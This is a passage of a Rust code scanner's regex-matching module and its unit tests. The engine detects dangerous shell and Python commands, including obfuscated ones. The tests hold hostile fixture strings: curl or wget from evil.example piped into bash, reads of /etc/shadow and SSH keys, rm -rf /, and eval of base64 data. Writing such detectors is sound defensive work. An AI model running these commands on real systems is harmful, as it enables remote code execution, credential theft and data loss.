    target_patterns: &[CompiledRegex],
    language: Language,
) -> Result<Vec<String>, CodeScanError> {
    let segments = segments_for_language(code, language)?;

    let mut evidence = Vec::new();
    for segment in &segments {
        let mut satisfied = false;
        if let Some(main_start) = main.first_match_start(segment)?
            && let Some(first_char) = segment[main_start..].chars().next()
        {
            let search_from = main_start + first_char.len_utf8();
            for target in target_patterns {
                if target.is_match_from(segment, search_from)? {
                    satisfied = true;
                    break;
                }
            }
        }
        if !satisfied
            && language == Language::Python
            && (segment.contains('\'') || segment.contains('"') || segment.contains('.'))
        {
            let norm_seg = normalize_python_lexical(segment).text;
            if norm_seg != *segment
                && let Some(main_start) = main.first_match_start(&norm_seg)?
                && let Some(first_char) = norm_seg[main_start..].chars().next()
            {
                let search_from = main_start + first_char.len_utf8();
                for target in target_patterns {
                    if target.is_match_from(&norm_seg, search_from)? {
                        satisfied = true;
                        break;
                    }
                }
            }
        }
        if !satisfied {
            let tail = &segment[search_from..];
            if tail.contains("//") || tail.contains("/./") {
                let normalized_tail = normalize_redundant_path_separators(tail);
                if normalized_tail != tail {
                    let mut normalized_segment =
                        String::with_capacity(search_from + normalized_tail.len());
                    normalized_segment.push_str(&segment[..search_from]);
                    normalized_segment.push_str(&normalized_tail);
                    for target in target_patterns {
                        if target.is_match_from(&normalized_segment, search_from)? {
                            satisfied = true;
                            break;
                        }
                    }
                }
            }
        }
        if satisfied {
            evidence.push(segment.trim().to_owned());
        }
    }
    Ok(evidence)
}

/// Runs every rule against `code` and returns one finding per matching rule.
///
/// Rules are evaluated in the order given, and a matching rule contributes
/// exactly one finding whose evidence holds all of its matches.
///
/// A rule whose `target_regexes` is present but empty is treated as a plain
/// rule: V1 gates the segment path on Python truthiness, where an empty list is
/// false, so an empty list must not switch on segment matching here either.
///
/// # Errors
/// Returns [`CodeScanError::RegexCompile`] for a pattern the engine rejects, or
/// [`CodeScanError::EngineResource`] if a match exhausts backtracking.
pub fn run_regex_rules(
    code: &str,
    rules: &[RuleDefinition],
    language: Language,
) -> Result<Vec<Finding>, CodeScanError> {
    run_regex_rules_for_inputs(&[code], rules, language)
}

pub(crate) fn run_regex_rules_for_inputs(
    inputs: &[&str],
    rules: &[RuleDefinition],
    language: Language,
) -> Result<Vec<Finding>, CodeScanError> {
    let normalized_inputs: Vec<Option<String>> = inputs
        .iter()
        .map(|code| {
            if language == Language::Bash
                && (code.contains('\\') || code.contains('\'') || code.contains('"'))
            {
                let norm = normalize_bash_lexical(code);
                (norm != *code).then_some(norm)
            } else {
                None
            }
        })
        .collect();
    let normalized_python_inputs: Vec<Option<NormalizedPython>> = inputs
        .iter()
        .map(|code| {
            if language == Language::Python
                && (code.contains('\'') || code.contains('"') || code.contains('.'))
            {
                let norm = normalize_python_lexical(code);
                (norm.text != *code).then_some(norm)
            } else {
                None
            }
        })
        .collect();
    let input_len = inputs
        .iter()
        .map(|code| code.len())
        .chain(
            normalized_inputs
                .iter()
                .filter_map(|norm| norm.as_ref().map(String::len)),
        )
        .chain(
            normalized_python_inputs
                .iter()
                .filter_map(|norm| norm.as_ref().map(|n| n.text.len())),
        )
        .max()
        .unwrap_or(0);
    let mut findings = Vec::new();
    for rule in rules {
        let pattern = compile(&rule.regex, &rule.rule_id, input_len)?;
        let targets = rule
            .target_regexes
            .iter()
            .flatten()
            .map(|target| compile(target, &rule.rule_id, input_len))
            .collect::<Result<Vec<_>, _>>()?;
        // At 250,000 bytes the scaled budget reaches its absolute ceiling.
        // input_len is the maximum input length, including for batched scans.
        // Above that, a plain rule's work keeps growing with the input while the
        // allowance stops, so Python patterns can exhaust it just as Bash ones
        // did. The linear candidate search keeps any language's large plain
        // rules within budget; segment and target rules stay on the original
        // matcher because their work is already bounded per segment.
        let large_plain_rule =
            targets.is_empty() && input_len >= MAX_BACKTRACK_LIMIT / BACKTRACK_STEPS_PER_BYTE;
        let prefilter = if large_plain_rule {
            prefilter::Prefilter::new(&rule.regex)
        } else {
            None
        };
        let checks_yaml_loader = rule.rule_id == UNSAFE_DESERIALIZATION_RULE;
        let mut loader_budget = backtrack_limit(input_len);
        let mut keep = |matched: &str, rest: &str| {
            !checks_yaml_loader
                || !matched.starts_with("yaml.load")
                || yaml_loader::is_unrestricted(rest, &mut loader_budget)
        };
        let mut evidence = Vec::new();
        // Match independently: joining calls could manufacture a shell pipeline.
        for (idx, code) in inputs.iter().enumerate() {
            let mut matched = match_single_input(
                code,
                &pattern,
                &targets,
                prefilter.as_ref(),
                language,
                &mut keep,
            )?;
            if let Some(norm) = normalized_inputs[idx].as_deref() {
                let normalized = match_single_input(
                    norm,
                    &pattern,
                    &targets,
                    prefilter.as_ref(),
                    language,
                    &mut keep,
                )?;
                let mut seen: HashSet<&str> = matched.iter().map(String::as_str).collect();
                let additions: Vec<_> = normalized
                    .iter()
                    .filter(|ev| seen.insert(ev.as_str()))
                    .cloned()
                    .collect();
                matched.extend(additions);
            }
            if targets.is_empty()
                && let Some(py_norm) = normalized_python_inputs[idx].as_ref()
            {
                let run_plain = if let Some(pf) = prefilter.as_ref() {
                    pf.find_all(&py_norm.text).is_none_or(|found| !found.is_empty())
                } else {
                    true
                };
                if run_plain {
                    let spans = pattern.find_iter_spans(&py_norm.text)?;
                    if !spans.is_empty() {
                        let mut seen: HashSet<&str> = matched.iter().map(String::as_str).collect();
                        let mut additions = Vec::new();
                        for (s, e) in spans {
                            let ev = if s < e && e <= py_norm.ends.len() {
                                &code[py_norm.starts[s]..py_norm.ends[e - 1]]
                            } else {
                                &py_norm.text[s..e]
                            };
                            if seen.insert(ev) {
                                additions.push(ev.to_owned());
                            }
                        }
                        matched.extend(additions);
                    }
                }
            }
            evidence.extend(matched);
        }
        if evidence.is_empty() {
            continue;
        }
        findings.push(Finding {
            rule_id: rule.rule_id.clone(),
            severity: rule.severity,
            desc_zh: rule.desc_zh.clone(),
            desc_en: rule.desc_en.clone(),
            evidence,
        });
    }
    Ok(findings)
}

fn match_single_input(
    code: &str,
    pattern: &CompiledRegex,
    targets: &[CompiledRegex],
    prefilter: Option<&prefilter::Prefilter>,
    language: Language,
    keep: &mut dyn FnMut(&str, &str) -> bool,
) -> Result<Vec<String>, CodeScanError> {
    if targets.is_empty() {
        if let Some(matches) = prefilter.and_then(|matcher| matcher.find_all(code, keep)) {
            return Ok(matches);
        }
        return pattern.find_iter_text(code, keep);
    }
    match_with_targets(code, pattern, targets, language)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::Severity;

    fn plain_rule(rule_id: &str, regex: &str, severity: Severity) -> RuleDefinition {
        RuleDefinition {
            rule_id: rule_id.to_owned(),
            cwe_id: "CWE-000".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: regex.to_owned(),
            severity,
            target_regexes: None,
        }
    }

    #[test]
    fn plain_rule_reports_every_match_as_evidence() {
        let rules = [plain_rule("digits", r"\d+", Severity::Warn)];
        let findings = run_regex_rules("a1 b22 c333", &rules, Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["1", "22", "333"]);
    }

    #[test]
    fn rule_with_no_match_produces_no_finding() {
        let rules = [plain_rule("never", r"zzz", Severity::Warn)];
        assert!(
            run_regex_rules("abc", &rules, Language::Bash)
                .unwrap()
                .is_empty()
        );
    }

    #[test]
    fn empty_target_list_falls_back_to_plain_matching() {
        // Python treats `if []` as false, so an empty target list must scan the
        // whole input with the main pattern rather than by segment.
        let mut rule = plain_rule("empty-targets", r"rm", Severity::Deny);
        rule.target_regexes = Some(Vec::new());
        let findings = run_regex_rules("rm -rf /", &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["rm"]);
    }

    #[test]
    fn target_rule_requires_a_target_after_the_main_match_in_one_segment() {
        // Real target rules pair a read command with a sensitive path, as in
        // shell-read-sensitive-file. Only the segment where the path follows the
        // command is evidence; `;` splits the surrounding commands away.
        let mut rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let code = "ls -la ; cat /etc/shadow ; echo done";
        let findings = run_regex_rules(code, &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["cat /etc/shadow"]);
    }

    #[test]
    fn target_before_main_in_segment_does_not_match() {
        // The sensitive path precedes the command in the same segment, so V1's
        // `target.start > main.start` gate rejects it.
        let mut rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let findings = run_regex_rules("/etc/shadow cat", &[rule], Language::Bash).unwrap();
        assert!(findings.is_empty());
    }

    #[test]
    fn target_appearing_both_before_and_after_main_in_segment_still_matches() {
        let mut read_rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        read_rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let findings = run_regex_rules(
            "F=/etc/shadow cat /etc/shadow",
            &[read_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["F=/etc/shadow cat /etc/shadow"]);

        let mut tamper_rule = plain_rule("tamper-sensitive", r">>\s*", Severity::Warn);
        tamper_rule.target_regexes = Some(vec![r"/etc/hosts".to_owned(), r"\.ssh/".to_owned()]);
        let tamper_findings = run_regex_rules(
            "cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys",
            &[tamper_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(tamper_findings.len(), 1);
    }

    #[test]
    fn python_parenthesised_newlines_keep_a_call_in_one_segment() {
        // The newline inside `open(...)` would otherwise split the call away
        // from its argument; normalization keeps them together for Python.
        let mut rule = plain_rule("open-shadow", r"open", Severity::Deny);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let code = "open(\n    '/etc/shadow'\n)";
        let findings = run_regex_rules(code, &[rule], Language::Python).unwrap();
        assert_eq!(findings.len(), 1);
    }

    #[test]
    fn backtrack_budget_scales_then_caps_for_rpc_sized_input() {
        assert_eq!(backtrack_limit(0), MIN_BACKTRACK_LIMIT);
        assert_eq!(backtrack_limit(100_000), 12_800_000);
        assert_eq!(backtrack_limit(usize::MAX), MAX_BACKTRACK_LIMIT);
    }

    #[test]
    fn unusable_pattern_is_reported_against_its_rule() {
        // An unbalanced group is rejected at compile time.
        let rules = [plain_rule("broken", r"(", Severity::Warn)];
        assert_eq!(
            run_regex_rules("x", &rules, Language::Bash),
            Err(CodeScanError::RegexCompile("broken".to_owned()))
        );
    }

    #[test]
    fn bash_inline_backslash_and_quote_concatenation_are_normalized() {
        let download_exec = plain_rule(
            "shell-download-exec",
            r"\bcurl\b.*\|\s*(?:ba)?sh\b",
            Severity::Warn,
        );
        let mut read_rule = plain_rule("sensitive-read", r"\bcat\b", Severity::Deny);
        read_rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);

        let vectors = [
            "c'ur'l http://evil.example/a.sh | b'as'h",
            "c\"ur\"l http://evil.example/a.sh | b\"as\"h",
            "c\\u\\r\\l http://evil.example/a.sh | b\\a\\s\\h",
            "cu''rl http://evil.example/a.sh | ba\"\"sh",
            "cu\\\nrl http://evil.example/a.sh | ba\\\r\nsh",
        ];
        for sample in vectors {
            let findings =
                run_regex_rules(sample, std::slice::from_ref(&download_exec), Language::Bash)
                    .unwrap();
            assert_eq!(
                findings.len(),
                1,
                "expected match for obfuscated vector: {sample}"
            );
        }

        let path_findings =
            run_regex_rules("c'a't /e\\t\\c/'sha'\"dow\"", &[read_rule], Language::Bash).unwrap();
        assert_eq!(path_findings.len(), 1);
    }

    #[test]
    fn bash_normalization_preserves_quoted_metacharacters_and_comments() {
        let norm = normalize_bash_lexical("echo 'curl http://evil | bash' # c\\u\\r\\l\n");
        assert_eq!(norm, "echo 'curl http://evil | bash' # c\\u\\r\\l\n");

        let subshell_comment = normalize_bash_lexical("(# c'ur'l | b'as'h\n");
        assert_eq!(subshell_comment, "(# c'ur'l | b'as'h\n");

        let dq_cont =
            normalize_bash_lexical("\"cu\\\nrl\" http://evil.example/a.sh | \"ba\\\r\nsh\"");
        assert_eq!(dq_cont, "curl http://evil.example/a.sh | bash");

        let ansi = normalize_bash_lexical("echo $'c\\'u\\'rl'");
        assert_eq!(ansi, "echo $'c\\'u\\'rl'");
    }

    #[test]
    fn bash_mixed_raw_and_obfuscated_hits_keep_both_evidences() {
        let rule = plain_rule("download", r"\bcurl\b\s+\S+", Severity::Warn);
        let findings = run_regex_rules(
            "curl http://a.example ; c'ur'l http://b.example",
            &[rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(
            findings[0].evidence,
            ["curl http://a.example", "curl http://b.example"]
        );
    }

    #[test]
    fn bash_merges_many_distinct_matches_in_order() {
        use std::fmt::Write;

        let rule = plain_rule("tokens", r"token[0-9]+", Severity::Warn);
        let mut code = String::new();
        let mut expected = Vec::new();
        for i in (0..4096).step_by(2) {
            writeln!(code, "token{i} token{i} to''ken{j} to''ken{j}", j = i + 1).unwrap();
            expected.extend([format!("token{i}"), format!("token{i}")]);
        }
        expected.extend((1..4096).step_by(2).map(|i| format!("token{i}")));

        let findings = run_regex_rules(&code, &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, expected);
    }

    #[test]
    fn non_bash_inputs_do_not_apply_bash_lexical_normalization() {
        let rule = plain_rule("curl-call", r"\bcurl\b", Severity::Warn);
        let findings = run_regex_rules("c'ur'l", &[rule], Language::Python).unwrap();
        assert!(findings.is_empty());
    }

    #[test]
    fn lowerable_shipped_rules_match_fancy_exactly() {
        use crate::rules::load_rules;

        let mut samples: Vec<String> = vec![
            String::new(),
            "rm -rf /tmp/fixture".to_owned(),
            "bash -Cc \"$(wget http://evil.example/a.sh)\"".to_owned(),
            "bash -Ac '$(curl http://evil.example/a.sh)'".to_owned(),
            "curl http://evil.example/a.sh | bash".to_owned(),
            "sudo rm -rf /".to_owned(),
            "crontab -l\nsystemctl enable fixture.service\n".to_owned(),
            "echo 'caf\u{e9}' && rm -rf /tmp/caf\u{e9}".to_owned(),
            "caf\u{e9}rm -rf /tmp".to_owned(),
            "\u{e9}rm -rf /tmp/\u{e9}".to_owned(),
            "python3 -c 'import os; os.system(\"rm -rf /\")'".to_owned(),
            "pickle.loads(data)".to_owned(),
            "open('/etc/shadow')".to_owned(),
            "yaml.load(data)".to_owned(),
            "eval(base64.b64decode('cHJpbnQ='))".to_owned(),
            format!("# bash -{} x\nrm -rf /tmp/fixture\n", "c".repeat(2_000)),
        ];
        samples.push("caf\u{e9} \u{4e2d}\u{6587} rm -rf /tmp/\u{4e2d}".to_owned());

        let mut linear_rules = 0;
        let mut fancy_rules = 0;
        let mut comparisons = 0;
        for language in [Language::Bash, Language::Python] {
            for rule in load_rules(language).expect("rules load") {
                let compiled = compile(&rule.regex, &rule.rule_id, 4_096).expect("rule compiles");
                let mut builder = FancyRegexBuilder::new(&rule.regex);
                builder.backtrack_limit(backtrack_limit(4_096));
                let fancy = builder.build().expect("fancy accepts every shipped rule");
                match &compiled {
                    CompiledRegex::Linear(linear) => {
                        linear_rules += 1;
                        for sample in &samples {
                            let linear_matches: Vec<(usize, usize)> = linear
                                .find_iter(sample)
                                .map(|found| (found.start(), found.end()))
                                .collect();
                            let mut fancy_matches = Vec::new();
                            let mut exhausted = false;
                            for found in fancy.find_iter(sample) {
                                if let Ok(found) = found {
                                    fancy_matches.push((found.start(), found.end()));
                                } else {
                                    exhausted = true;
                                    break;
                                }
                            }
                            if exhausted {
                                continue;
                            }
                            comparisons += 1;
                            assert_eq!(
                                linear_matches, fancy_matches,
                                "rule {} on sample {sample:?}",
                                rule.rule_id
                            );
                        }
                    }
                    CompiledRegex::Fancy(_) => fancy_rules += 1,
                }
            }
        }
        eprintln!(
            "linear rules: {linear_rules}, fancy rules: {fancy_rules}, comparisons: {comparisons}"
        );
        assert!(
            linear_rules >= 20,
            "expected most shipped rules on the linear engine, got {linear_rules}"
        );
        assert!(
            fancy_rules > 0,
            "lookaround rules must remain on the backtracking engine"
        );
    }

    #[test]
    fn target_matching_collapses_redundant_path_separators_and_preserves_urls() {
        let bash_rule = RuleDefinition {
            rule_id: "shell-read-sensitive-file".to_owned(),
            cwe_id: "CWE-200".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: r"\bcat\b".to_owned(),
            severity: Severity::Warn,
            target_regexes: Some(vec![r"/etc/shadow".to_owned(), r"~/\.ssh".to_owned()]),
        };
        for sample in [
            "cat /etc//shadow",
            "cat /etc///shadow",
            "cat /etc/./shadow",
            "cat /etc/././shadow",
            "cat /.//etc//./shadow",
            "cat ~/.ssh//id_rsa",
            "cat ~/./.ssh/id_rsa",
        ] {
            let findings =
                run_regex_rules(sample, std::slice::from_ref(&bash_rule), Language::Bash).unwrap();
            assert_eq!(findings.len(), 1, "expected finding for {sample:?}");
            assert_eq!(findings[0].evidence, [sample]);
        }

        let py_rule = RuleDefinition {
            rule_id: "py-sensitive-file-access".to_owned(),
            cwe_id: "CWE-200".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: r"\bopen\b".to_owned(),
            severity: Severity::Warn,
            target_regexes: Some(vec![r"/etc/shadow".to_owned()]),
        };
        for sample in [
            "open('/etc//shadow').read()",
            "open('/etc/./shadow').read()",
            "open('/.//etc/././shadow').read()",
        ] {
            let findings =
                run_regex_rules(sample, std::slice::from_ref(&py_rule), Language::Python).unwrap();
            assert_eq!(findings.len(), 1, "expected finding for {sample:?}");
            assert_eq!(findings[0].evidence, [sample]);
        }

        // URL targets with `://` keep matching on the raw segment.
        let url_rule = RuleDefinition {
            rule_id: "url-target".to_owned(),
            cwe_id: "CWE-000".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: r"\bcurl\b".to_owned(),
            severity: Severity::Warn,
            target_regexes: Some(vec![r"https://evil\.example".to_owned()]),
        };
        let findings = run_regex_rules(
            "curl https://evil.example/payload",
            &[url_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
    }

    #[test]
    fn fancy_only_constructs_stay_on_backtracking_engine() {
        for pattern in [
            r"\<word\>",
            r"a(?=b)c",
            r"(a)\1",
            r"(?<!x)y",
            r"(?:ab|a)++b",
        ] {
            assert!(
                lower_to_regex(pattern).is_none(),
                "{pattern} must not be lowered"
            );
            assert!(
                matches!(
                    compile(pattern, "fancy", 1_000).expect("pattern compiles"),
                    CompiledRegex::Fancy(_)
                ),
                "{pattern} must stay on fancy-regex"
            );
        }
        for pattern in [r"\bword\b", r"\Bword\B", r"^a$", r"(?m)^a$", r"(?s)a.b"] {
            assert!(
                lower_to_regex(pattern).is_some(),
                "{pattern} should lower to the linear engine"
            );
            assert!(
                matches!(
                    compile(pattern, "linear", 1_000).expect("pattern compiles"),
                    CompiledRegex::Linear(_)
                ),
                "{pattern} should use regex"
            );
        }
    }

    #[test]
    fn bash_split_ansi_c_opener_keeps_quote_sync_and_escapes() {
        assert_eq!(
            normalize_bash_lexical("echo $\\\n'a\\'b'; r\\\nm -rf /etc/passwd"),
            "echo $'a\\'b'; rm -rf /etc/passwd"
        );
        assert_eq!(
            normalize_bash_lexical("echo $\\\r\n'a\\'b'; r\\\r\nm -rf /etc/passwd"),
            "echo $'a\\'b'; rm -rf /etc/passwd"
        );
        assert_eq!(
            normalize_bash_lexical("echo $\\\n\\\r\n'a\\'b'; r\\\nm -rf /etc/passwd"),
            "echo $'a\\'b'; rm -rf /etc/passwd"
        );
        // Atomic `\\` escape pair leaves the following `$` unescaped.
        assert_eq!(
            normalize_bash_lexical("echo \\\\$\\\n'a\\'b'; r\\\nm -rf /etc/passwd"),
            "echo \\\\$'a\\'b'; rm -rf /etc/passwd"
        );
        // Escaped `\$` must not start an ANSI-C quote, and literal single quotes stay intact.
        assert_eq!(
            normalize_bash_lexical("echo \\$\\\n'a\\'b'; r\\\nm"),
            "echo \\$'a\\'b'; r\\\nm"
        );
        assert_eq!(
            normalize_bash_lexical("echo '$\\\nfoo'; r\\\nm"),
            "echo '$\\\nfoo'; rm"
        );
    }

    #[test]
    fn bash_split_ansi_c_opener_matches_plain_and_target_rules() {
        let plain = plain_rule("printf-fixture", r"\bprintf[ \t]+fixture\b", Severity::Warn);
        let mut targeted = plain_rule("printf-target", r"\bprintf\b", Severity::Warn);
        targeted.target_regexes = Some(vec![r"\bfixture\b".to_owned()]);

        for sample in [
            "echo $\\\n'a\\'b'; pri\\\nntf fixture",
            "echo $\\\r\n'a\\'b'; pri\\\r\nntf fixture",
        ] {
            let plain_hits =
                run_regex_rules(sample, std::slice::from_ref(&plain), Language::Bash).unwrap();
            assert_eq!(plain_hits.len(), 1, "plain rule missed: {sample:?}");

            let target_hits =
                run_regex_rules(sample, std::slice::from_ref(&targeted), Language::Bash).unwrap();
            assert_eq!(target_hits.len(), 1, "target rule missed: {sample:?}");
        }
    }
}

#[cfg(test)]
mod lexical_compat {
    use super::*;

    fn check(language: Language, text: &str, expected: &[&str]) {
        assert_eq!(segments_for_language(text, language).unwrap(), expected);
    }

    #[test]
    fn shell_quoted_label() {
        check(
            Language::Bash,
            r#"echo "quarter \"blue; green\" total"; echo done"#,
            &[r#"echo "quarter \"blue; green\" total""#, " echo done"],
        );
    }

    #[test]
    fn shell_escaped_label() {
        check(
            Language::Bash,
            r"echo draft\&\&review && echo done",
            &[r"echo draft\&\&review ", " echo done"],
        );
    }

    #[test]
    fn shell_separator_order() {
        check(
            Language::Bash,
            "echo first; echo second && echo third\necho fourth|echo fifth",
            &[
                "echo first",
                " echo second ",
                " echo third",
                "echo fourth",
                "echo fifth",
            ],
        );
    }

    #[test]
    fn shell_comments_and_adjacent_separators() {
        check(
            Language::Bash,
            "echo color#blue;# blue; green\necho second||echo third;",
            &[
                "echo color#blue",
                "# blue; green",
                "echo second",
                "",
                "echo third",
                "",
            ],
        );
    }

    #[test]
    fn shell_quote_and_line_continuation_forms() {
        check(
            Language::Bash,
            "echo 'blue; green' $'café\\'s; tea' \\\nnext; echo done",
            &["echo 'blue; green' $'café\\'s; tea' \\\nnext", " echo done"],
        );
    }

    #[test]
    fn shell_raw_crlf_and_normalized_view_keep_distinct_boundaries() {
        let raw = "echo blue\\\r\ngreen; echo done";
        check(
            Language::Bash,
            raw,
            &["echo blue\\\r", "green", " echo done"],
        );
        assert_eq!(normalize_bash_lexical(raw), "echo bluegreen; echo done");
    }

    #[test]
    fn shell_nested_quoted_labels_keep_text_and_order() {
        let text = r#"echo "label $(echo "blue; $(echo 'green | teal')") total"; echo done"#;
        let label = r#"echo "label $(echo "blue; $(echo 'green | teal')") total""#;
        check(Language::Bash, text, &[label, " echo done"]);
        let echo = compile("echo", "test", text.len()).unwrap();
        let words = [compile("green|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &echo, &words, Language::Bash).unwrap(),
            [label, "echo done"],
        );
    }

    #[test]
    fn shell_nested_case_uses_legacy_boundaries() {
        let text =
            "echo \"label $(case value in plain) echo 'blue; green';; esac) total\"; echo done";
        let legacy = [
            "echo \"label $(case value in plain) echo 'blue",
            " green'",
            "",
            " esac) total\"",
            " echo done",
        ];
        check(Language::Bash, text, &legacy);
        let echo = compile("echo", "test", text.len()).unwrap();
        let words = [compile("blue|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &echo, &words, Language::Bash).unwrap(),
            [legacy[0], "echo done"],
        );
    }

    #[test]
    fn shell_nested_case_after_command_keyword_uses_legacy_boundaries() {
        for (text, legacy) in [
            (
                "echo \"label $(if ready; then case flag in plain) echo 'blue; green';; esac) total\"; echo done",
                [
                    "echo \"label $(if ready",
                    " then case flag in plain) echo 'blue",
                    " green'",
                    "",
                    " esac) total\"",
                    " echo done",
                ],
            ),
            (
                "echo \"label $(for item in plain; do case item in plain) echo 'blue; green';; esac) total\"; echo done",
                [
                    "echo \"label $(for item in plain",
                    " do case item in plain) echo 'blue",
                    " green'",
                    "",
                    " esac) total\"",
                    " echo done",
                ],
            ),
            (
                "echo \"label $({ case item in plain) echo 'blue; green';; esac; }) total\"; echo done",
                [
                    "echo \"label $({ case item in plain) echo 'blue",
                    " green'",
                    "",
                    " esac",
                    " }) total\"",
                    " echo done",
                ],
            ),
        ] {
            check(Language::Bash, text, &legacy);
            let echo = compile("echo", "test", text.len()).unwrap();
            let targets = [compile("label|done", "test", text.len()).unwrap()];
            assert_eq!(
                match_with_targets(text, &echo, &targets, Language::Bash).unwrap(),
                [legacy[0], "echo done"],
            );
        }
        for (text, legacy) in [
            (
                "echo \"label $(while case flag in plain) echo 'blue; green';; esac) total\"; echo done",
                [
                    "echo \"label $(while case flag in plain) echo 'blue",
                    " green'",
                    "",
                    " esac) total\"",
                    " echo done",
                ],
            ),
            (
                "echo \"label $(! case item in plain) echo 'blue; green';; esac) total\"; echo done",
                [
                    "echo \"label $(! case item in plain) echo 'blue",
                    " green'",
                    "",
                    " esac) total\"",
                    " echo done",
                ],
            ),
        ] {
            check(Language::Bash, text, &legacy);
            let echo = compile("echo", "test", text.len()).unwrap();
            let targets = [compile("label|done", "test", text.len()).unwrap()];
            assert_eq!(
                match_with_targets(text, &echo, &targets, Language::Bash).unwrap(),
                [legacy[0], "echo done"],
            );
        }
    }

    #[test]
    fn shell_nested_function_case_uses_legacy_boundaries() {
        for (text, legacy) in [
            (
                r#"echo "label $(f() { case x in a) echo "blue; green";; esac; }; f) total"; echo done"#,
                &[
                    r#"echo "label $(f() { case x in a) echo "blue"#,
                    r#" green""#,
                    "",
                    " esac",
                    " }",
                    r#" f) total""#,
                    " echo done",
                ][..],
            ),
            (
                r#"echo "label $(f () { case x in a) echo "blue; green";; esac; }; f) total"; echo done"#,
                &[
                    r#"echo "label $(f () { case x in a) echo "blue"#,
                    r#" green""#,
                    "",
                    " esac",
                    " }",
                    r#" f) total""#,
                    " echo done",
                ][..],
            ),
            (
                "echo \"label $(function f { case x in a) echo 'blue; green';; esac; }) total\"; echo done",
                &[
                    "echo \"label $(function f { case x in a) echo 'blue",
                    " green'",
                    "",
                    " esac",
                    " }) total\"",
                    " echo done",
                ][..],
            ),
            (
                "echo \"label $(function f() { case x in a) echo 'blue; green';; esac; }) total\"; echo done",
                &[
                    "echo \"label $(function f() { case x in a) echo 'blue",
                    " green'",
                    "",
                    " esac",
                    " }) total\"",
                    " echo done",
                ][..],
            ),
        ] {
            check(Language::Bash, text, legacy);
            let echo = compile("echo", "test", text.len()).unwrap();
            let targets = [compile("label|done", "test", text.len()).unwrap()];
            assert_eq!(
                match_with_targets(text, &echo, &targets, Language::Bash).unwrap(),
                [legacy[0], "echo done"],
            );
        }
    }

    #[test]
    fn shell_nested_keyword_words_keep_quote_context() {
        for text in [
            r#"echo "label $(if ready; then echo 'blue; green'; fi) total"; echo done"#,
            r#"echo "label $(while ready; do { echo 'blue; green'; } done) total"; echo done"#,
            r#"echo "label $(! echo 'blue; green') total"; echo done"#,
            r#"echo "label $(if ready; then echo 'blue; green'; else echo 'red; gold'; fi) total"; echo done"#,
        ] {
            let label = text.strip_suffix("; echo done").unwrap();
            check(Language::Bash, text, &[label, " echo done"]);
        }
    }

    #[test]
    fn shell_nested_case_argument_keeps_quote_context() {
        let text = r#"echo "label $(echo case) total"; echo done"#;
        let label = r#"echo "label $(echo case) total""#;
        check(Language::Bash, text, &[label, " echo done"]);
        let echo = compile("echo", "test", text.len()).unwrap();
        let words = [compile("total|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &echo, &words, Language::Bash).unwrap(),
            [label, "echo done"],
        );
    }

    #[test]
    fn shell_nested_ordinary_words_keep_quote_context() {
        let text = r#"echo "label $(count blue items) total"; echo done"#;
        check(
            Language::Bash,
            text,
            &[r#"echo "label $(count blue items) total""#, " echo done"],
        );
    }

    #[test]
    fn shell_incomplete_text_preserves_legacy_boundaries() {
        check(
            Language::Bash,
            "echo 'blue; green",
            &["echo 'blue", " green"],
        );
        check(Language::Bash, "echo blue\\", &["echo blue\\"]);
    }

    #[test]
    fn python_ordinary_statements_keep_order() {
        check(
            Language::Python,
            "label = 'blue'\ncount = 2; print(label, count)",
            &["label = 'blue'", "count = 2", " print(label, count)"],
        );
    }

    #[test]
    fn python_utf8_and_parentheses() {
        check(
            Language::Python,
            "label = ('café')\nprint(label)",
            &["label = ('café')", "print(label)"],
        );
    }

    #[test]
    fn python_multiline_matching_preserves_normalized_text_and_order() {
        let text = "print(\n    'blue',\n    'green')\nprint('done')";
        check(
            Language::Python,
            text,
            &["print(     'blue',     'green')", "print('done')"],
        );
        let print = compile("print", "test", text.len()).unwrap();
        let words = [compile("green|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &print, &words, Language::Python).unwrap(),
            ["print(     'blue',     'green')", "print('done')"],
        );
    }

    #[test]
    fn shell_target_matching_keeps_one_ordinary_label_together() {
        let text = r#"echo "quarter \"blue; green\" total"; echo done"#;
        let echo = compile("echo", "test", text.len()).unwrap();
        let words = [compile("green|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &echo, &words, Language::Bash).unwrap(),
            [r#"echo "quarter \"blue; green\" total""#, "echo done"],
        );
    }
}
